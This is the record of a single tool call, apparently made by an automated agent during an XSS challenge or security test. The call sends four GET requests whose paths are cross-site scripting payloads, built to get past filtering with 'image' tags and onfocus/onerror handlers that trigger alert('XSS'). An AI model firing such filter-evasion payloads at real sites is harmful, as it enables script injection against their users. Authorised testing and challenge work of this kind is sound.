# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, check if onfocus bypasses alert lock via synthetic focus event dispatch in check.js","directly_call_identifier":"try_onfocus_payload_bypass","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"concurrent":1,"delay-seconds":1.5,"https":"no","max-body-size":8192,"method":"GET","paths":"\u003cimage/onfocus=alert('XSS')\u003e\n\u003cimage/onerror=alert('XSS')\u003e\n\u003cimage/src=x/onerror=alert('XSS')\u003e\n\u003cimage/onfocus=alert`XSS`\u003e\n","redirect-times":0,"timeout":20}}
```

